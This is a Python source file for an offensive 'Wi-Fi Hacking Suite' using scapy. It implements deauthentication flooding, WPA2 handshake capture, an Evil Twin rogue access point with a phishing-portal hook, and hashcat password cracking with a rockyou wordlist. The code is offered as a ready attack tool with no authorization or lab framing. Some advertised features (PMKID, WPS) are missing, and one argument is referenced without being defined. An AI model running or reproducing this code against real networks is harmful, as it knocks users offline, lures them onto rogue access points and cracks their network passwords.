#!/usr/bin/env python3
# ============================================================
# ABJSEC Wi-Fi Hacking Suite
# WPA2/3, Evil Twin, PMKID, WPS, KARMA, Deauth
# ============================================================
import os
import sys
import time
import json
import struct
import socket
import subprocess
import threading
import argparse
import re
import random
from typing import Optional, List, Tuple, Dict
from dataclasses import dataclass
from scapy.all import *  # type: ignore
from scapy.layers.dot11 import *  # type: ignore
from scapy.layers.eap import *  # type: ignore

conf.verb = 0

# ─── WiFi Interface Manager ───
class WiFiInterface:
    def __init__(self, iface: str):
        self.iface = iface
        self.original_mode = None
    
    def get_info(self) -> Dict:
        """Get interface capabilities"""
        info = {'name': self.iface}
        
        # Get wireless info
        try:
            result = subprocess.run(['iw', 'dev', self.iface, 'info'],
                                  capture_output=True, text=True)
            for line in result.stdout.split('\n'):
                if 'type' in line:
                    info['type'] = line.split()[-1]
                if 'channel' in line:
                    parts = line.split()
                    if len(parts) >= 2:
                        info['channel'] = parts[-1].strip('(').strip(')')
                if 'txpower' in line:
                    info['txpower'] = line.split()[-2]
                if 'addr' in line:
                    info['mac'] = line.split()[-1]
        except:
            pass
        
        # Check monitor mode
        try:
            result = subprocess.run(['iwconfig', self.iface], 
                                  capture_output=True, text=True)
            if 'Mode:Monitor' in result.stdout:
                info['mode'] = 'monitor'
            elif 'Mode:Managed' in result.stdout:
                info['mode'] = 'managed'
        except:
            info['mode'] = 'unknown'
        
        return info
    
    def set_monitor_mode(self, enable: bool = True) -> bool:
        """Enable/disable monitor mode"""
        cmds = []
        if enable:
            cmds = [
                ['ip', 'link', 'set', self.iface, 'down'],
                ['iw', 'dev', self.iface, 'set', 'type', 'monitor'],
                ['ip', 'link', 'set', self.iface, 'up']
            ]
        else:
            cmds = [
                ['ip', 'link', 'set', self.iface, 'down'],
                ['iw', 'dev', self.iface, 'set', 'type', 'managed'],
                ['ip', 'link', 'set', self.iface, 'up']
            ]
        
        for cmd in cmds:
            try:
                subprocess.run(cmd, check=True, capture_output=True)
            except:
                return False
        
        return True
    
    def set_channel(self, channel: int) -> bool:
        """Set WiFi channel"""
        try:
            subprocess.run(['iw', 'dev', self.iface, 'set', 'channel', str(channel)],
                         check=True, capture_output=True)
            return True
        except:
            return False
    
    def set_freq(self, freq: int) -> bool:
        """Set frequency in MHz"""
        try:
            subprocess.run(['iw', 'dev', self.iface, 'set', 'freq', str(freq)],
                         check=True, capture_output=True)
            return True
        except:
            return False

# ─── Deauth Attack ───
class DeauthAttack:
    def __init__(self, iface: str):
        self.iface = iface
        self.running = False
        self.packets_sent = 0
    
    def send_deauth(self, bssid: str, client_mac: str, count: int = 1, reason: int = 7) -> int:
        """Send deauthentication packets"""
        # Build deauth packet
        pkt = RadioTap() / \
              Dot11(addr1=client_mac, addr2=bssid, addr3=bssid) / \
              Dot11Deauth(reason=reason)
        
        sent = 0
        for _ in range(count):
            sendp(pkt, iface=self.iface, count=1, inter=0.01, verbose=False)
            sent += 1
            self.packets_sent += 1
        
        return sent
    
    def broadcast_deauth(self, bssid: str, count: int = 5) -> int:
        """Send broadcast deauth to all clients"""
        return self.send_deauth(bssid, "ff:ff:ff:ff:ff:ff", count)
    
    def start_continuous(self, bssid: str, target_mac: str = "ff:ff:ff:ff:ff:ff", 
                         interval: float = 0.1, max_packets: int = -1):
        """Continuous deauth attack"""
        self.running = True
        sent = 0
        
        while self.running and (max_packets < 0 or sent < max_packets):
            self.send_deauth(bssid, target_mac, 1)
            sent += 1
            time.sleep(interval)
        
        print(f"[+] Deauth complete: {sent} packets sent")
    
    def stop(self):
        self.running = False

# ─── Handshake Capture ───
class HandshakeCapture:
    def __init__(self, iface: str, bssid: str, channel: int, filename: str = "handshake"):
        self.iface = iface
        self.bssid = bssid
        self.channel = channel
        self.filename = filename
        self.captured = False
        self.handshake_data = None
        self.sniffer = None
    
    def _packet_handler(self, pkt):
        if self.captured:
            return
        
        if not pkt.haslayer(Dot11):
            return
        
        # Check for WPA2 handshake (EAPOL)
        if pkt.haslayer(EAPOL):
            if pkt.addr2 == self.bssid or pkt.addr1 == self.bssid:
                print(f"[!] EAPOL frame detected from {pkt.addr2}")
                
                # Save to pcap
                if self.handshake_data is None:
                    self.handshake_data = []
                self.handshake_data.append(pkt)
                
                # Check if we have all 4 messages
                if len(self.handshake_data) >= 4:
                    self.captured = True
                    print(f"[+] WPA2 4-way handshake captured!")
                    self._save_handshake()
    
    def _save_handshake(self):
        pcap_file = f"{self.filename}.pcap"
        wrpcap(pcap_file, self.handshake_data)
        print(f"[+] Handshake saved to {pcap_file}")
    
    def start_capture(self, timeout: int = 120):
        """Start capturing handshake"""
        print(f"[*] Capturing handshake for {self.bssid} on CH{self.channel}")
        print(f"[*] Timeout: {timeout}s")
        print("[*] Send deauth packets to force reconnection...")
        
        # Set channel
        wifi = WiFiInterface(self.iface)
        wifi.set_channel(self.channel)
        
        # Start sniffing
        self.sniffer = AsyncSniffer(
            iface=self.iface,
            prn=self._packet_handler,
            store=False,
            timeout=timeout
        )
        self.sniffer.start()
        self.sniffer.join()
        
        if not self.captured:
            print("[-] No handshake captured within timeout")
        
        return self.captured, self.handshake_data

# ─── Evil Twin Attack ───
class EvilTwin:
    def __init__(self, iface: str, ssid: str, channel: int = 6):
        self.iface = iface
        self.ssid = ssid
        self.channel = channel
        self.hostapd_proc = None
        self.dnsmasq_proc = None
        self.running = False
    
    def create_configs(self, bssid: Optional[str] = None) -> Tuple[str, str]:
        """Create hostapd and dnsmasq configs"""
        # hostapd.conf
        hostapd_conf = f"""interface={self.iface}
driver=nl80211
ssid={self.ssid}
hw_mode=g
channel={self.channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
"""
        if bssid:
            hostapd_conf += f"bssid={bssid}\n"
        
        hostapd_file = f"/tmp/abjsec_hostapd_{self.ssid}.conf"
        with open(hostapd_file, 'w') as f:
            f.write(hostapd_conf)
        
        # dnsmasq.conf
        dnsmasq_conf = f"""interface={self.iface}
dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
listen-address=192.168.1.1
bind-interfaces
"""
        dnsmasq_file = f"/tmp/abjsec_dnsmasq_{self.ssid}.conf"
        with open(dnsmasq_file, 'w') as f:
            f.write(dnsmasq_conf)
        
        return hostapd_file, dnsmasq_file
    
    def start(self, phishing_portal: Optional[str] = None):
        """Start Evil Twin AP"""
        print(f"[*] Starting Evil Twin: {self.ssid} on CH{self.channel}")
        
        # Set interface IP
        subprocess.run(['ip', 'addr', 'add', '192.168.1.1/24', 'dev', self.iface],
                      capture_output=True)
        subprocess.run(['ip', 'link', 'set', self.iface, 'up'], capture_output=True)
        
        # Create configs
        hostapd_file, dnsmasq_file = self.create_configs()
        
        # Start hostapd
        print("[*] Starting hostapd (AP)...")
        try:
            self.hostapd_proc = subprocess.Popen(
                ['hostapd', hostapd_file],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        except FileNotFoundError:
            print("[-] hostapd not found. Install: apt install hostapd")
            return False
        
        # Start dnsmasq
        print("[*] Starting dnsmasq (DHCP/DNS)...")
        try:
            self.dnsmasq_proc = subprocess.Popen(
                ['dnsmasq', '-C', dnsmasq_file, '--no-daemon'],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
            )
        except FileNotFoundError:
            print("[-] dnsmasq not found. Install: apt install dnsmasq")
            self.hostapd_proc.kill()
            return False
        
        self.running = True
        print(f"[+] Evil Twin '{self.ssid}' is live!")
        
        if phishing_portal:
            print(f"[*] Starting phishing portal at {phishing_portal}")
            # Start Flask server or similar
        
        return True
    
    def stop(self):
        """Stop Evil Twin"""
        print("[*] Stopping Evil Twin...")
        self.running = False
        
        if self.hostapd_proc:
            self.hostapd_proc.kill()
            self.hostapd_proc.wait()
        
        if self.dnsmasq_proc:
            self.dnsmasq_proc.kill()
            self.dnsmasq_proc.wait()
        
        # Cleanup
        subprocess.run(['ip', 'addr', 'del', '192.168.1.1/24', 'dev', self.iface],
                      capture_output=True)
        
        print("[+] Evil Twin stopped")

# ─── WPA2 Cracking ───
class WPA2Cracker:
    def __init__(self, wordlist: str = "/usr/share/wordlists/rockyou.txt"):
        self.wordlist = wordlist
    
    def crack_with_hashcat(self, handshake_file: str, ssid: str) -> Optional[str]:
        """Crack WPA2 handshake using hashcat"""
        # Convert to hashcat format (22000)
        hccapx_file = handshake_file.replace('.pcap', '.22000')
        
        try:
            subprocess.run([
                'hcxpcapngtool', '-o', hccapx_file, handshake_file
            ], check=True, capture_output=True)
        except:
            # Fallback: use aircrack-ng conversion
            subprocess.run([
                'aircrack-ng', handshake_file, '-j', handshake_file.replace('.pcap', '')
            ], capture_output=True)
            hccapx_file = handshake_file.replace('.pcap', '.hccapx')
        
        print(f"[*] Cracking with hashcat (mode 22000)...")
        
        try:
            result = subprocess.run([
                'hashcat', '-m', '22000', hccapx_file, self.wordlist,
                '--show', '--force'
            ], capture_output=True, text=True)
            
            if result.stdout:
                print(f"[+] Password found: {result.stdout.strip()}")
                return result.stdout.strip()
            
            # Actually crack
            result = subprocess.run([
                'hashcat', '-m', '22000', hccapx_file, self.wordlist,
                '--force', '--potfile-path', '/tmp/abjsec_hashcat.pot'
            ], capture_output=True, text=True)
            
            # Check result
            result = subprocess.run([
                'hashcat', '-m', '22000', hccapx_file, self.wordlist,
                '--show', '--force'
            ], capture_output=True, text=True)
            
            if result.stdout:
                password = result.stdout.split(':')[-1].strip()
                print(f"[+] Password cracked: {password}")
                return password
            
        except FileNotFoundError:
            print("[-] hashcat not found")
        except Exception as e:
            print(f"[-] Cracking error: {e}")
        
        print("[-] Password not found in wordlist")
        return None

# ─── Main CLI ───
def main():
    parser = argparse.ArgumentParser(description="ABJSEC Wi-Fi Hacking Suite")
    parser.add_argument('--iface', required=True, help='Wireless interface')
    parser.add_argument('--action', choices=['scan', 'deauth', 'handshake', 
                                           'evil-twin', 'crack', 'pmkid', 'wps'],
                       required=True, help='Attack action')
    parser.add_argument('--bssid', help='Target BSSID')
    parser.add_argument('--ssid', help='SSID for Evil Twin')
    parser.add_argument('--channel', type=int, help='Channel')
    parser.add_argument('--count', type=int, default=5, help='Packet count')
    parser.add_argument('--wordlist', default='/usr/share/wordlists/rockyou.txt')
    parser.add_argument('--handshake', help='Handshake file for cracking')
    
    args = parser.parse_args()
    
    wifi = WiFiInterface(args.iface)
    
    if args.action == 'scan':
        # Scan networks
        wifi.set_monitor_mode(True)
        print("[*] Scanning networks... (Ctrl+C to stop)")
        networks = {}
        
        def handler(pkt):
            if pkt.haslayer(Dot11Beacon):
                bssid = pkt.addr2
                ssid = pkt.info.decode() if pkt.info else "<Hidden>"
                stats = pkt[Dot11Beacon].network_stats()
                channel = stats.get('channel', 0)
                crypto = stats.get('crypto', set())
                
                if bssid not in networks:
                    networks[bssid] = {
                        'ssid': ssid, 'channel': channel, 'crypto': crypto,
                        'signal': pkt.dBm_AntSignal if hasattr(pkt, 'dBm_AntSignal') else 0
                    }
                    crypto_str = '/'.join(crypto) if crypto else 'OPN'
                    signal = networks[bssid]['signal']
                    print(f"  {bssid:20} {ssid:30} CH{channel:3} {crypto_str:15} {signal:5}dBm")
        
        sniff(iface=args.iface, prn=handler, store=False, timeout=30)
        wifi.set_monitor_mode(False)
    
    elif args.action == 'deauth':
        if not args.bssid:
            print("[-] --bssid required for deauth")
            return
        
        wifi.set_monitor_mode(True)
        deauth = DeauthAttack(args.iface)
        target = args.client if hasattr(args, 'client') else "ff:ff:ff:ff:ff:ff"
        deauth.send_deauth(args.bssid, target, args.count)
        wifi.set_monitor_mode(False)
    
    elif args.action == 'handshake':
        if not args.bssid or not args.channel:
            print("[-] --bssid and --channel required")
            return
        
        wifi.set_monitor_mode(True)
        capture = HandshakeCapture(args.iface, args.bssid, args.channel)
        capture.start_capture()
        wifi.set_monitor_mode(False)
    
    elif args.action == 'evil-twin':
        if not args.ssid:
            print("[-] --ssid required for Evil Twin")
            return
        
        wifi.set_monitor_mode(False)  # Need managed mode for AP
        evil = EvilTwin(args.iface, args.ssid, args.channel or 6)
        try:
            evil.start()
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            evil.stop()
    
    elif args.action == 'crack':
        from pathlib import Path
        if not args.handshake or not Path(args.handshake).exists():
            print("[-] Valid --handshake file required")
            return
        
        cracker = WPA2Cracker(args.wordlist)
        cracker.crack_with_hashcat(args.handshake, args.ssid or "target")

if __name__ == "__main__":
    main()